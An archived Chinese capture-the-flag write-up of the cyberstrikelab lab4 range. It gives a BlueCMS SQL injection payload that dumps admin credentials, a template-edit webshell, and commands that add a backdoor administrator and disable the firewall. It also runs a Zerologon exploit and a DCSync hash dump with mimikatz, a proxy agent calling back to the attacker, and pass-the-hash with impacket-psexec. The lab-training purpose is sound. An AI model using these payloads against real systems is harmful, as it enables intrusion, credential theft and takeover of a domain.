---
title: cyber-lab4
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab4
published_at: '2026-01-13'
archived_at: '2027-01-02'
category: 04-vuln-research
tags:
- emo
summary: lab4 精简思路\n1 这靶场越加简单，10拿shell后直接上传猕猴桃，添加一个用户rpd登入后打域控提权置空域控机器密码，然后拿域控hash，最后才搭个代理，pth拿20，30主机flag。这题看别的师傅，发现30主机有永恒之蓝，给30主机添加用户后上线cs，然后拿hash打20主机。
  cyberstrikela...
license: 版权归原作者所有
content_hash: sha256:3b77f964d5f420f626917779c286324b0754b2cd26c2a9c50066896aeeb29998
---

> **原文标题**：cyber-lab4
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab4>
> **发布日期**：2026-01-13 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab4

精简思路

```
这靶场越加简单，10拿shell后直接上传猕猴桃，添加一个用户rpd登入后打域控提权置空域控机器密码，然后拿域控hash，最后才搭个代理，pth拿20，30主机flag。这题看别的师傅，发现30主机有永恒之蓝，给30主机添加用户后上线cs，然后拿hash打20主机。
```

[cyberstrikelab—lab1-7—WP-先知社区](https://xz.aliyun.com/news/16810)

[Lab4](https://www.yuque.com/yuqueyonghu20ymon/ct8qga/cef95rydtiaup8h9)

## bluecms1.6 sql注入 + 后台getshell-flag1

扫一下扫到一个主机，但是直接不能访问

![image-20260113163302533](./images/01.webp)

扫全端口，可以扫到一个5820端口,bluecms的站点

![image-20260113160924373](./images/02.webp)

[bluecms v1.6 SQL注入 - Fengzun - 博客园](https://www.cnblogs.com/fengzun/articles/17932952.html),这个cms的ad_js.php存在sql注入的漏洞

![image-20260113161600843](./images/03.webp)

获取管理员用户名和密码

```
ad_js.php?ad_id=1 UNION SELECT 1,2,3,4,5,6,GROUP_CONCAT(admin_name,0x3a,pwd) FROM blue_admin
```

![image-20260113161629632](./images/04.webp)

解码得**admin123456**，访问 `/admin`自动跳转进行登录，然后编辑模板，可以写马进行拿shell，但是保存路径呢？

![image-20260113165317042](./images/05.webp)

可以写个错误的文件名，看报错名就知道路径了

![image-20260113165307867](./images/06.webp)

所以路径就是`templates/default/index.php`

![image-20260113165326027](./images/07.webp)

连马拿flag1

![image-20260113165751398](./images/08.webp)

当然还有其它getshell方法，如下，不过差不多

[Bluecms后台任意修改文件getshell_bluecms 靶场获取getshell-CSDN博客](https://blog.csdn.net/weixin_72007549/article/details/127540398)

## CVE-2020-1472域控提权-flag02 & flag03

发现有内网，上传fscan扫

![image-20260113170633501](./images/09.png)

发现3台主机，没其它信息

![image-20260113171107353](./images/10.webp)

发现dns server服务在30主机，说明30主机是域控服务器，拿就是和lab3一样利用域控提权打域控了

![image-20260113170926950](./images/11.png)

```
所以最简单的思路就是用kali打了，先上线cs，然后上传猕猴桃后直接用lab3的域控提权，直接哈希传递就行了
```

kali连vpn

```
sudo openvpn --config cyberstrikelab.com-lab4.ovpn --keepalive 10 60 --route-nopull --route 192.168.10.0 255.255.255.0 &
#这样忽略服务端推送的所有路由配置”。这样它就不会改你的默认网关了。然后手动把需要的那个内网段补回
```

上线cs

```
./teamserver 172.16.233.2 111111
```

![image-20260113190924630](./images/12.webp)

蚁剑上传，哦对，要添加用户

```
REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
net user hack Admin@123 /add
net localgroup Administrators hack /add
netsh firewall set opmode disable
```

代理都不用，直接rpd

```
xfreerdp /u:hack /p:'Admin@123' /v:192.168.10.10 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
#/tls-seclevel:0 参数，降低安全验证等级，允许连接旧系统。
```

然后上线cs

![image-20260113191322492](./images/13.webp)

然后上传猕猴桃直接打CVE-2020-1472域控提权，不过要知道30主机的主机名，ping一下就知道了

```
ping -a 192.168.20.30
```

![image-20260113192141886](./images/14.webp)

打下面这个命令，发现确实存在这个cve-输出了`NetrServerAuthenticate2: 0x00000000`

```
shell mimikatz.exe "lsadump::zerologon /target:192.168.20.30 /account:WIN-7NRTJO59O7N$ "exit"
```

![image-20260113192532176](./images/15.webp)

```
shell mimikatz.exe "lsadump::zerologon /target:192.168.20.30 /ntlm /null /account:WIN-7NRTJO59O7N$ /exploit" "exit"
```

![image-20260113192933901](./images/16.webp)

置空成功，去拿hash

```
shell mimikatz.exe "lsadump::dcsync /csv /domain:cyberstrikelab.com /dc:WIN-7NRTJO59O7N.cyberstrikelab.com /user:administrator /authuser:WIN-7NRTJO59O7N$ /authpassword:\"\" /authntlm" "exit"
```

![image-20260113193032232](./images/17.webp)

然后就直接打pth就行了（前面都不需搭代理，这里需要搭一下）

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

```
proxychains4 impacket-psexec -hashes :00f995cbe63fd30411f44d434b8dac98 cyberstrikelab.com/administrator@192.168.20.20
```

![image-20260113193431134](./images/18.webp)

```
proxychains4 impacket-psexec -hashes :00f995cbe63fd30411f44d434b8dac98 cyberstrikelab.com/administrator@192.168.20.30
```

![image-20260113193518966](./images/19.webp)
